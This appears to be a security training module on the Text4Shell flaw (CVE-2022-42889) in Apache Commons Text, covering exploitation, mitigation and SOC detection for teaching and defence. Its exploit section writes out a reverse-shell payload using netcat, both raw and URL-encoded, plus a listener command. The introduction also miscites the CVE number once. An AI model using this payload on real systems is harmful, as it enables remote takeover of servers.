<!-- htb-academy-module: 439 -->

# Introduction to Text4Shell
---

The Apache Software Foundation issued a security advisory on October 13, 2022, regarding a highly significant zero-day cybersecurity vulnerability found in Apache Common Text versions 1.5 to 1.9. This vulnerability, known as

CVE-2022-42899

or Text4shell, has been assigned a severity rating of 9.8 out of 10 according to the CVSSv3 calculator due to its potential for remote code execution when exploited. Although several Proof of Concepts (PoCs) demonstrating the vulnerability are being developed regularly with each subsequent fix, the recommended solution is to upgrade to the most recent version, 1.10.


---
## Introduction to Text4Shell

Text4Shell is a critical vulnerability that affects the Apache Commons Text library, which is widely used for string algorithm operations. Discovered on October 13, 2022, and assigned the identifier CVE-2022-42889, Text4Shell has raised concerns within the cybersecurity community due to its potential for remote code execution (RCE). The vulnerability was brought to light by security researcher Alvaro Muoz, who found that the library's default interpolators, specifically the StringSubstitutor class, could be exploited to evaluate scripts in an insecure manner. This means that if organizations utilize the library without proper precautions, it could inadvertently execute malicious code. Given its severity rating of 9.8 on the CVSS scale, Text4Shell poses a significant threat to organizations relying on Apache Commons Text, highlighting the importance of promptly addressing and mitigating this vulnerability.


---
## Vulnerability Details

Apache Commons Text is a freely available library designed to facilitate various text manipulation tasks. It is recognized by the Apache Software Foundation (ASF) as an extension to the standard Java Development Kit (JDK), offering additional functionalities for text processing.

Within the range of versions 1.5 to 1.9, Apache Commons Text is affected by a security vulnerability known as CVE-2022-42889. While a Proof of Concept (PoC) has been published, there have been no reported instances of the vulnerability being exploited thus far.

To address this security issue, the Apache Software Foundation has released a security advisory specifically addressing Apache Commons Text. The advisory explains that CVE-2022-42889 arises from the process of variable interpolation performed by the library. In versions 1.5 through 1.9, the default set of lookup instances, such as "script," "dns," and "url," include interpolators that have the potential to lead to remote code execution.

According to cybersecurity researchers, users who are running Java 15 or a more recent version can mitigate the risk as script interpolation is not applied in these versions. However, it's important to note that the vulnerability could still be exploited through alternative attack vectors, including DNS or malicious URLs.


# Attack Vectors
---

Attack vectors are the different methods or paths through which a vulnerability or security flaw can be exploited by malicious actors. In the case of the Apache Commons Text vulnerability (CVE-2022-42889), there are various attack vectors that adversaries could potentially utilize to exploit the vulnerability.

One potential attack vector involves leveraging the default interpolators within the library, specifically the StringSubstitutor class. By crafting malicious scripts and injecting them into the interpolation process, attackers may be able to execute unauthorized code remotely.

Additionally, the vulnerability can be exploited through other vectors such as DNS (Domain Name System) or malicious URLs. By manipulating the input data in a way that triggers the vulnerable code path, attackers can potentially execute arbitrary commands or compromise the integrity and security of the affected system.

It's worth noting that the specific attack vectors may vary depending on the context and implementation of the Apache Commons Text library. It is crucial for organizations and users to promptly address the vulnerability by applying the recommended fixes and updates provided by the Apache Software Foundation to mitigate the risk of exploitation through these attack vectors.


# How to Exploit
---

Exploiting the Text4Shell vulnerability involves crafting a payload that takes advantage of the insecure script evaluation in the StringSubstitutor class of the Apache Commons Text library. Here are the steps to exploit Text4Shell:


`1. Identify the vulnerable application:` Determine if the application you are targeting is using Apache Commons Text versions 1.5 to 1.9, as these versions are affected by the Text4Shell vulnerability.


`2. Construct the payload:` Create a payload that leverages the `${script:}` prefix to execute arbitrary commands. For example, a payload to open a reverse shell connection could be `${script:java.lang.Runtime.getRuntime().exec('nc 192.168.49.1 9090 -e /bin/sh')}`. Customize the IP address and port in the payload as per your setup.


`3. Encode the payload:` URL encode the payload to ensure it is correctly interpreted by the application. Tools like `urllib.parse.quote()` in Python or online URL encoding websites can help with this step.


`4. Identify the target URL:` Determine the URL of the vulnerable endpoint where the payload will be injected. This URL typically includes a parameter or input that undergoes string interpolation or substitution.


`5. Inject the payload:`Append the encoded payload to the target URL parameter, ensuring proper URL encoding. For example, if the parameter is `search`, the URL may look like `http://web.app/text4shell/attack?search=%24%7Bscript%3Ajava.lang.Runtime.getRuntime%28%29.exec%28%27nc%20192.168.49.1%209090%20-e%20%2Fbin%2Fsh%27%29%7D`.


`6. Trigger the payload:` Visit the crafted URL, either through a web browser or using tools like cURL or `wget` from the command line. The vulnerable application will process the payload and, if successful, execute the desired command.


`7. Listen for the reverse shell:` If the payload is successful, set up a listener on the specified IP address and port to capture the reverse shell connection. For example, use the `nc -nlvp 9090` command to listen on port 9090 for incoming connections.


To demonstrate the exploit, we will be using a repository that contains a simple Text4Shell vulnerable application. To clone the repository, please use the following command:

`git clone https://github.com/karthikuj/cve-2022-42889-text4shell-docker`


To create a Docker image with the vulnerable app using the provided Dockerfile, execute the following command:

`docker build -t [image-name] .`


To create a container from the previously built Docker image, use the following command:

`docker run -d -p [host-port]:[container-port] [image-name]`


Replace `[host-port]` with the desired port number on the host machine, and `[container-port]` with the corresponding port number specified in the Dockerfile or the application's configuration. (Example docker container run --name=text4shell -p 8080:8080) Additionally, replace `[image-name]` with the name of the Docker image you created.

With our vulnerable app successfully running, it's time to proceed with exploiting it. The application can be accessed at `localhost:8080`, and it expects a string parameter in the URL as follows:

localhost:8080/?param=<string>

Replace `<string>` with the desired value to be passed as the parameter to the vulnerable application.

To exploit the vulnerability, you can construct a payload using the Text4Shell exploit technique described earlier. Ensure that you URL encode the payload appropriately before appending it to the parameter value.


For example, if your payload is `${script:java.lang.Runtime.getRuntime().exec('nc 192.168.49.1 9090 -e /bin/sh')}`, you would construct the URL as follows:

`localhost:8080/?param=%24%7Bscript%3Ajava.lang.Runtime.getRuntime().exec%28%27nc%20192.168.49.1%209090%20-e%20%2Fbin%2Fsh%27%29%7D`


Make sure to set up a listening connection on the specified IP address and port (e.g., `nc -nlvp 9090`) to receive the reverse shell connection if the exploit is successful.

Instead of getting reverse shell, for the detection of vulnerability we can also use curl command to trigger request.

Please exercise caution when performing such demonstrations and ensure that you have appropriate authorization and consent for any testing activities.


# Detection and Mitigation
---

To mitigate this vulnerability, it is crucial to implement measures during the build, deployment, and runtime detection stages. Updating the application to version 1.10 is recommended. If you have been affected by CVE-2022-42889, it is advised to promptly update the application to the most recent version of Apache Commons Text.

To mitigate the Text4Shell vulnerability in Apache Commons Text, there are several strategies you can follow:


`1. Upgrade to the latest version:` If possible, upgrade to the latest version of Apache Commons Text (1.10.0). This version includes the necessary fixes and removes the vulnerable properties from the default behavior.


`2. Configure StringSubstitutor with safe StringLookup:` If upgrading is not feasible, you can configure the StringSubstitutor with a safe StringLookup configuration. By default, the interpolator includes properties like DefaultStringLookup.DNS, DefaultStringLookup.URL, and DefaultStringLookup.SCRIPT, which can be used to perform potentially insecure lookups. The Apache team has addressed this by removing these properties from the default behavior.


`3. Use a custom Map<String, StringLookup>:`The StringSubstitutor allows you to map strings to specific string lookups using a custom Map<String, StringLookup>. This way, you can control which properties are available for interpolation and limit the potential risk of executing unwanted scripts.


Remember to review and customize the configuration according to your specific needs and security requirements.

By following these mitigation strategies, you can protect your application from the Text4Shell vulnerability and reduce the risk of unauthorized script execution.


# Text4Shell and SOC Analysts
---

In a

blog post

, Apache's security team provided additional context on the comparison between Log4Shell and Text4Shell vulnerabilities. While both vulnerabilities have names ending with "4Shell," they differ in their nature and impact.

Log4Shell (CVE-2021-44228) allowed string interpolation from the log message body, which commonly contains untrusted input. This made it easier for applications to inadvertently pass in untrusted input without proper validation, increasing the risk of exploitation.

In contrast, Text4Shell is a vulnerability specific to the Apache Commons Text library. This library provides utilities for working with strings and includes a feature called string substitution. It allows users to replace specific pieces of text with other values. The StringSubstitutor class, part of Apache Commons Text, is responsible for this functionality.

The StringSubstitutor class substitutes variables within a string with corresponding values. The standard format for interpolation/substitution is "${prefix: name}", where "prefix" represents the lookup key, and "name" refers to the strings whose values are processed by the lookup methods.

It is important to note that the relevant method in Apache Commons Text is explicitly intended for string interpolation and is well-documented, reducing the likelihood of inadvertently passing untrusted input without proper validation.

While both vulnerabilities share a naming convention, Log4Shell and Text4Shell differ in their execution and impact. Understanding these distinctions helps provide clarity on the nature of the Text4Shell vulnerability within the Apache Commons Text library.

To successfully exploit the Text4Shell vulnerability, the following conditions must be met:


1. Vulnerable Apache Commons Text Versions: The vulnerability affects Apache Commons Text versions 1.5 through 1.9. These specific versions are susceptible to the Text4Shell vulnerability. However, the issue has been addressed and fixed in version 1.10. Upgrading to version 1.10 or later mitigates the vulnerability.
2. Vulnerable StringSubstitutor Configuration: Exploiting Text4Shell requires the usage of StringSubstitutor in a vulnerable configuration. The vulnerable configuration allows for insecure string interpolation, enabling the execution of arbitrary code. It is crucial to ensure that the StringSubstitutor is not configured to perform unsafe evaluations of user-provided inputs.
3. Acceptance of Arbitrary, Attacker-Controlled Input: The application utilizing Apache Commons Text and StringSubstitutor must accept arbitrary and attacker-controlled input that undergoes string interpolation. If the input data is properly validated, sanitized, or restricted, the potential for successful exploitation is significantly reduced.
4. JDK Vulnerability: Early reports suggest that versions 15 and above of the JDK are not vulnerable to the Text4Shell vulnerability. However, it is important to note that new proof-of-concept (POCs) have emerged that demonstrate successful exploitation on JDK 15+. Therefore, it is advised to stay updated with the latest security advisories and patches for the JDK to mitigate potential risks.


By understanding these conditions, developers, system administrators and SOC analysts can take appropriate measures to mitigate and detection the Text4Shell vulnerability.

So as a SOC analyst we can search for those keywords on log files to detect any exploit attempt:

- "`${script:`"

- "`${url:`"

- "`${dns:`"

- "`script`java.lang.Runtime.getRuntime*"

Example Nginx payload:


![](images/module-439-001.png)


Detecting post-compromise activity is indeed crucial to identify any signs of a successful exploit and mitigate further damage. Here are some strategies and indicators to hunt for suspicious activities following a compromise:


`1. System Information Discovery:` Monitor for abnormal system information discovery activities, such as unauthorized access to sensitive files, querying system information (e.g., running system commands like `whoami`, `hostname`, etc.), or extracting system configuration details. Look for any unusual or unexpected access patterns that deviate from regular system administration tasks.


`2. Suspicious Process Creation:` Keep an eye on process creation events and identify any suspicious or unauthorized processes being spawned. Look for unusual or unexpected process names, processes with suspicious parent-child relationships, or processes running with elevated privileges. Monitor for processes that are commonly used by attackers for persistence or lateral movement, such as `cmd.exe`, `powershell.exe`, or any uncommon binaries.


`3. Command Execution Attempts:` Monitor for unusual or suspicious command execution attempts. This includes commands executed through system shells, scripting languages, or built-in tools like PowerShell or WMI. Look for commands that perform file downloads, remote code execution, or any commands that are known to be used by attackers for reconnaissance or lateral movement.


`4. Outbound Connections to Remote Hosts:` Monitor network traffic and identify any suspicious outbound connections from compromised systems. Look for connections to known malicious IP addresses or domains, communication over non-standard ports, or any communication patterns that deviate from normal traffic behavior. Analyze the content of network traffic for signs of data exfiltration, command and control (C2) communications, or attempts to establish unauthorized remote access.


`5. Anomalous User Behavior:` Watch for abnormal user behavior, such as unusual login activity, privilege escalation attempts, or unauthorized access to sensitive resources. Monitor for any suspicious activity related to user accounts, such as unusual file modifications, changes to system configurations, or attempts to escalate privileges.


`6. Intrusion Detection Systems and Endpoint Protection:` Deploy intrusion detection systems (IDS) and endpoint protection solutions to detect and alert on known attack patterns, malicious code execution, or suspicious behavior. Leverage threat intelligence feeds and regularly update security signatures to enhance detection capabilities.


`7. Security Information and Event Management (SIEM):` Utilize SIEM solutions to aggregate and correlate security event logs from various sources, enabling centralized monitoring and alerting. Implement custom rules and correlation logic to detect specific post-compromise activities based on your organization's security requirements and threat landscape.


Remember, the effectiveness of post-compromise detection relies on implementing a comprehensive security monitoring program, conducting regular security assessments, and staying informed about emerging threats. It's essential to continuously update detection rules, perform threat hunting exercises, and collaborate with incident response teams to proactively identify and respond to post-compromise activities promptly.


# Conclusion
---

In conclusion, the discovery of the Text4Shell vulnerability has underscored the significance of effective security monitoring and incident response capabilities for SOC analysts. The vulnerability, present in Apache Commons Text versions 1.5 through 1.9, emphasizes the need for proactive detection and mitigation strategies.

SOC analysts should focus on identifying exploitation attempts by monitoring for suspicious activities such as abnormal process creation, command execution, and system information discovery. However, given the possibility of missed exploitation attempts, it is equally important to detect post-compromise activities. SOC analysts should be vigilant for signs of compromised systems, including suspicious outbound connections, shell spawning, and other indicators of compromise.

By implementing a robust security monitoring program, SOC analysts can better detect and respond to potential compromises. Utilizing intrusion detection systems, endpoint protection, SIEM solutions, and customized detection rules can enhance the ability to identify and mitigate the Text4Shell vulnerability.

Continuous improvement and staying updated with the latest security intelligence, including patching and upgrading to secure versions of Apache Commons Text, are essential for mitigating the risk of Text4Shell and other similar vulnerabilities. By effectively monitoring for and responding to security incidents, SOC analysts play a crucial role in safeguarding organizations against emerging threats and maintaining a strong security posture.


